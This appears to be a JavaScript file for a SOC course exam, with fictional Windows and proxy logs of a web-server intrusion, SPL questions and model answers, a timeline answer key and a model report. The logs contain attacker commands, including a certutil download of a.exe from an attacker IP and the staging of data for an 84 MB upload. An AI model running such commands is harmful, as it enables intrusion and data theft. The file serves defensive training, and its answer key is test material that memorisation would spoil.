/* Course 6 — timed assessment (exam-c6): ten plain-English questions answered in SPL against a practice dataset, then a timeline. Fictional data; external addresses are documentation ranges. */
window.SOC = window.SOC || {};
(function (S) {
  S.exams = S.exams || {};
  S.exams.c6 = { kind: "lab", lab: "exam-c6", mins: 90,
    intro: "Ninety minutes, two parts. <b>Part 1:</b> ten questions in plain English — write SPL for each and run it against the practice dataset. Your query is <b>executed and graded on its results</b> (same events, or the same aggregate rows; column names and order do not matter). <b>Part 2:</b> order the intrusion and write a short timeline. Pass requires <b>8 of 10 queries correct and the timeline in the right order</b>. The practice engine supports a subset of SPL (no OR, eval, timechart or streamstats) — real Splunk depth is shown in your BOTS work (Project 3), which is separate." };

  const p2 = n => String(n).padStart(2, "0");
  const T = s => `2026-12-05 ${p2(Math.floor(s / 3600))}:${p2(Math.floor(s % 3600 / 60))}:${p2(s % 60)}`;
  const at = (h, m, s) => h * 3600 + m * 60 + (s || 0);
  const ev = [];
  const sec = o => ev.push(Object.assign({ index: "wineventlog", sourcetype: "WinEventLog:Security" }, o));
  const sys = o => ev.push(Object.assign({ index: "wineventlog", sourcetype: "WinEventLog:System", EventCode: 7045 }, o));
  const px = o => ev.push(Object.assign({ index: "proxy", sourcetype: "proxy", method: "GET", status: 200 }, o));

  // background logons
  [["a.lee", "CV-FIN-WS07", "10.20.4.31"], ["k.osei", "CV-SAL-WS02", "10.20.5.21"], ["d.chen", "CV-HR-WS03", "10.20.4.77"], ["j.berg", "CV-ADM-WS01", "10.20.2.10"]].forEach(([u, h, ip], i) => {
    sec({ _time: T(at(7, 50 + i * 2, 11)), EventCode: 4624, user: u, host: h, src_ip: "-", LogonType: 2 });
    sec({ _time: T(at(8, 1 + i, 30)), EventCode: 4624, user: u, host: "CV-FS01", src_ip: ip, LogonType: 3 }); });
  sec({ _time: T(at(8, 31, 2)), EventCode: 4624, user: "j.berg", host: "CV-DB01", src_ip: "10.20.2.10", LogonType: 10 });
  for (let i = 0; i < 4; i++) sec({ _time: T(at(1 + i, 0, 4)), EventCode: 4625, user: "svc_backup", host: "CV-FS01", src_ip: "10.20.1.15", LogonType: 3 });
  // brute force against CV-WEB01 (internet-facing, 10.20.0.80)
  const tried = ["administrator", "administrator", "administrator", "admin", "admin", "admin"]; for (let i = 0; i < 24; i++) tried.push("svc_web");
  tried.forEach((u, i) => sec({ _time: T(at(2, 10, 0) + i * 19), EventCode: 4625, user: u, host: "CV-WEB01", src_ip: "203.0.113.77", LogonType: 3 }));
  sec({ _time: T(at(2, 20, 41)), EventCode: 4624, user: "svc_web", host: "CV-WEB01", src_ip: "203.0.113.77", LogonType: 3 });
  // execution
  const pr = (t, p, par, c, h, u) => sec({ _time: T(t), EventCode: 4688, user: u || "svc_web", host: h || "CV-WEB01", process: p, parent: par, cmd: c });
  pr(at(2, 21, 30), "C:\\Windows\\System32\\cmd.exe", "C:\\Windows\\System32\\wsmprovhost.exe", "cmd.exe /c whoami /all");
  pr(at(2, 22, 5), "C:\\Windows\\System32\\certutil.exe", "C:\\Windows\\System32\\cmd.exe", "certutil -urlcache -split -f http://203.0.113.77/a.exe C:\\ProgramData\\a.exe");
  pr(at(2, 23, 40), "C:\\ProgramData\\a.exe", "C:\\Windows\\System32\\cmd.exe", "C:\\ProgramData\\a.exe -install");
  pr(at(2, 31, 2), "C:\\ProgramData\\a.exe", "C:\\Windows\\System32\\services.exe", "C:\\ProgramData\\a.exe -svc", "CV-WEB01", "SYSTEM");
  pr(at(3, 41, 0), "C:\\ProgramData\\rar.exe", "C:\\ProgramData\\a.exe", "C:\\ProgramData\\rar.exe a -hp C:\\ProgramData\\d.rar C:\\Temp\\export", "CV-WEB01", "SYSTEM");
  pr(at(8, 5, 12), "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "C:\\Windows\\explorer.exe", "\"OUTLOOK.EXE\"", "CV-FIN-WS07", "a.lee");
  pr(at(8, 9, 40), "C:\\Windows\\System32\\notepad.exe", "C:\\Windows\\explorer.exe", "notepad.exe C:\\Users\\d.chen\\notes.txt", "CV-HR-WS03", "d.chen");
  // persistence
  sys({ _time: T(at(2, 30, 58)), host: "CV-WEB01", ServiceName: "WebHelperSvc", ImagePath: "C:\\ProgramData\\a.exe -svc", user: "LocalSystem" });
  sys({ _time: T(at(9, 12, 0)), host: "CV-HR-WS03", ServiceName: "GoogleUpdaterService", ImagePath: "\"C:\\Program Files (x86)\\Google\\GoogleUpdater\\updater.exe\" --system --windows-service", user: "LocalSystem" });
  // lateral movement + DB dump
  sec({ _time: T(at(3, 5, 17)), EventCode: 4624, user: "svc_web", host: "CV-DB01", src_ip: "10.20.0.80", LogonType: 3 });
  pr(at(3, 6, 2), "C:\\Program Files\\Microsoft SQL Server\\Client SDK\\ODBC\\170\\Tools\\Binn\\bcp.exe", "C:\\Windows\\System32\\wsmprovhost.exe", "bcp CRM.dbo.Customers out C:\\Temp\\export\\c.dat -c -T", "CV-DB01");
  // proxy: beacon
  { let t = at(2, 32, 0), k = 0; const j = [1, -2, 0, 2, -1, 1, 0, -2]; while (t < at(4, 30, 0)) { px({ _time: T(t), src: "10.20.0.80", dest: "api.cdn-health.example", url: "https://api.cdn-health.example/v2/ping", bytes_out: 610 + (k % 3) * 4 }); t += 60 + j[k % j.length]; k++; } }
  px({ _time: T(at(2, 22, 6)), src: "10.20.0.80", dest: "203.0.113.77", url: "http://203.0.113.77/a.exe", bytes_out: 312 });
  px({ _time: T(at(3, 44, 9)), src: "10.20.0.80", dest: "files.drop-store.example", url: "https://files.drop-store.example/upload", method: "POST", bytes_out: 84213440 });
  // proxy: normal users
  const norm = [["10.20.4.31", "outlook.office365.com"], ["10.20.4.31", "www.bbc.co.uk"], ["10.20.5.21", "salesforce.example"], ["10.20.4.77", "portal.harborbenefits.example"], ["10.20.2.10", "learn.microsoft.com"], ["10.20.5.21", "outlook.office365.com"], ["10.20.4.77", "outlook.office365.com"]];
  for (let i = 0; i < 42; i++) { const [s, d] = norm[i % norm.length]; px({ _time: T(at(8, 0, 0) + i * 173), src: s, dest: d, url: "https://" + d + "/", bytes_out: 900 + (i * 37) % 4000 }); }
  px({ _time: T(at(9, 40, 0)), src: "10.20.2.10", dest: "backup.cv-corp-cloud.example", url: "https://backup.cv-corp-cloud.example/api/put", method: "POST", bytes_out: 6400000 });
  ev.sort((a, b) => a._time < b._time ? -1 : a._time > b._time ? 1 : 0).forEach((e, i) => e._id = i + 1);

  const Qs = [
    ["q1", "Count failed logons (EventCode 4625) for each source IP.", "EventCode=4625 | stats count by src_ip"],
    ["q2", "For source 203.0.113.77 only, how many failed logons were there against each account?", "EventCode=4625 src_ip=203.0.113.77 | stats count by user"],
    ["q3", "Show every successful logon (4624) from 203.0.113.77 as a table of time, user, host and logon type.", "EventCode=4624 src_ip=203.0.113.77 | table _time user host LogonType"],
    ["q4", "List every process-creation event (4688) for the account svc_web on CV-WEB01, with time and command line.", "EventCode=4688 user=svc_web host=CV-WEB01 | table _time cmd"],
    ["q5", "Find every service installation (7045) on any host and show time, host, service name and image path.", "EventCode=7045 | table _time host ServiceName ImagePath"],
    ["q6", "Which destination did 10.20.0.80 contact most often through the proxy? Return only the top destination and its count.", "sourcetype=proxy src=10.20.0.80 | stats count by dest | sort -count | head 1"],
    ["q7", "Find proxy requests that sent more than 10 MB (bytes_out > 10000000). Show time, source, destination and bytes_out.", "sourcetype=proxy | where bytes_out > 10000000 | table _time src dest bytes_out"],
    ["q8", "On which hosts did svc_web log on successfully (4624)? One row per host with the number of logons.", "EventCode=4624 user=svc_web | stats count by host"],
    ["q9", "How many distinct internal sources contacted api.cdn-health.example? Return one number.", "sourcetype=proxy dest=api.cdn-health.example | stats dc(src)"],
    ["q10", "Show every process-creation event (4688) where the process ran from C:\\ProgramData\\ on any host, with time, host and command line.", "EventCode=4688 process=C:\\ProgramData\\* | table _time host cmd"]];

  S.labs.push({ id: "exam-c6", area: "siem", exam: true, examFor: "c6", title: "C6 assessment: SPL questions and the CV-WEB01 intrusion", mins: 90,
    brief: `<p><b>Situation</b> · Overnight on 5 Dec 2026 the proxy flagged an 84 MB upload from <b>10.20.0.80 (CV-WEB01, internet-facing IIS server)</b>. You have a practice index with Windows Security and System events and proxy logs for the day (<code>index</code>, <code>sourcetype</code>, <code>host</code> and the fields listed in the search pane).</p>
<p><b>Context</b> · <code>svc_web</code> is the IIS application-pool account and should only log on locally on CV-WEB01. <b>CV-DB01</b> holds the CRM database. <code>j.berg</code> is a server administrator. <code>backup.cv-corp-cloud.example</code> is the sanctioned backup service. <code>svc_backup</code>'s stale credential on 10.20.1.15 is a known ticket.</p>
<p><b>Part 1:</b> answer each question with SPL — use <i>Run</i> under each question to test it. <b>Part 2:</b> order the intrusion, pin the events that prove the key steps, decide and write the timeline.</p>`,
    events: ev, fields: ["_time", "index", "sourcetype", "host", "EventCode", "user", "src_ip", "LogonType", "process", "parent", "cmd", "ServiceName", "ImagePath", "src", "dest", "url", "method", "status", "bytes_out"],
    qs: [...Qs.map(([id, q, model]) => ({ id, q, type: "spl", model, why: "One correct form: " + model })),
      { id: "order", q: "Part 2 — put the intrusion in order (1 = first).", type: "order",
        o: ["Lateral logon to CV-DB01 and bcp export of the Customers table", "84 MB POST to files.drop-store.example", "Password guessing ending in a successful svc_web logon from 203.0.113.77", "certutil downloads a.exe from 203.0.113.77", "WebHelperSvc service installed and api.cdn-health.example beaconing every ~60 s begins", "rar.exe packs C:\\Temp\\export into a password-protected archive"],
        a: [2, 3, 4, 0, 5, 1], why: "02:10–02:20 guessing/success → 02:22 certutil download → 02:31 service + 02:32 beacon → 03:05 lateral logon and 03:06 bcp export → 03:41 rar → 03:44 upload." }],
    groups: [{ n: "SPL queries (8 of 10)", qs: Qs.map(x => x[0]), min: 8 }, { n: "Timeline in correct order", q: "order", k: "tl" }],
    key: [
      { a: "events", f: { EventCode: 4624, src_ip: "203.0.113.77" }, g: "tl", why: "The successful svc_web logon from the attacker" },
      { a: "events", f: { EventCode: 4624, host: "CV-DB01", user: "svc_web" }, g: "tl", why: "The lateral logon to CV-DB01" },
      { a: "events", f: { dest: "files.drop-store.example" }, why: "The 84 MB upload" },
      { a: "events", f: { EventCode: 7045, ServiceName: "WebHelperSvc" }, why: "The persistence service" }],
    verdict: "tp", sev: "critical", esc: true,
    iocs: { good: ["203.0.113.77", "api.cdn-health.example", "files.drop-store.example", "WebHelperSvc", "a.exe"], bad: ["10.20.1.15", "backup.cv-corp-cloud.example", "GoogleUpdaterService", "10.20.2.10"] },
    ents: ["CV-WEB01", "svc_web", "203.0.113.77", "CV-DB01"],
    model: `<p><b>Summary.</b> CV-WEB01 was compromised by password guessing against the IIS application-pool account svc_web, used to install a persistent implant, then to reach CV-DB01, export the CRM Customers table and upload about 84 MB to an external file host.</p>
<p><b>Timeline (UTC, 5 Dec 2026).</b> 02:10:00–02:19:11 30 × 4625 from 203.0.113.77 (administrator ×3, admin ×3, then svc_web ×24) → 02:20:41 4624 svc_web, type 3, from 203.0.113.77 → 02:21:30 <code>whoami /all</code> → 02:22:05 <code>certutil -urlcache … http://203.0.113.77/a.exe C:\\ProgramData\\a.exe</code> (proxy confirms) → 02:23:40 a.exe -install → 02:30:58 7045 <b>WebHelperSvc</b> (C:\\ProgramData\\a.exe -svc, LocalSystem); 02:31:02 started by services.exe as SYSTEM → 02:32 onwards beacon to <code>api.cdn-health[.]example</code> every ~60 s → 03:05:17 4624 svc_web on <b>CV-DB01</b> from 10.20.0.80 → 03:06:02 <code>bcp CRM.dbo.Customers out C:\\Temp\\export\\c.dat</code> → 03:41:00 rar.exe (child of a.exe, SYSTEM) archives C:\\Temp\\export with a password → 03:44:09 POST 84,213,440 bytes to <code>files.drop-store[.]example</code>.</p>
<p><b>Verdict:</b> true positive, critical — probable theft of customer data (personal data: privacy/legal notification may apply). <b>Escalated</b> as a major incident. Recommend: isolate CV-WEB01; contain CV-DB01 per Tier 2 decision; disable svc_web and stop it from network logons; block 203.0.113.77 and both domains; remove WebHelperSvc after evidence collection; determine where c.dat was staged (the rar ran on CV-WEB01, so the export was copied there — Tier 2 to confirm); review why an internet-facing server accepts NTLM network logons from the internet.</p>
<p><b>Not part of it:</b> svc_backup failures from 10.20.1.15 (known ticket), GoogleUpdaterService on CV-HR-WS03 (IT-deployed), j.berg's 6.4 MB upload to the sanctioned backup service.</p>`,
    pitfalls: "Using OR in the practice engine (not supported — use field=value* or two searches); answering q6 without | head 1; counting only svc_web failures in q1; ordering the beacon before the download; listing the sanctioned backup upload as exfiltration; missing that the export came from CV-DB01." });
})(window.SOC);
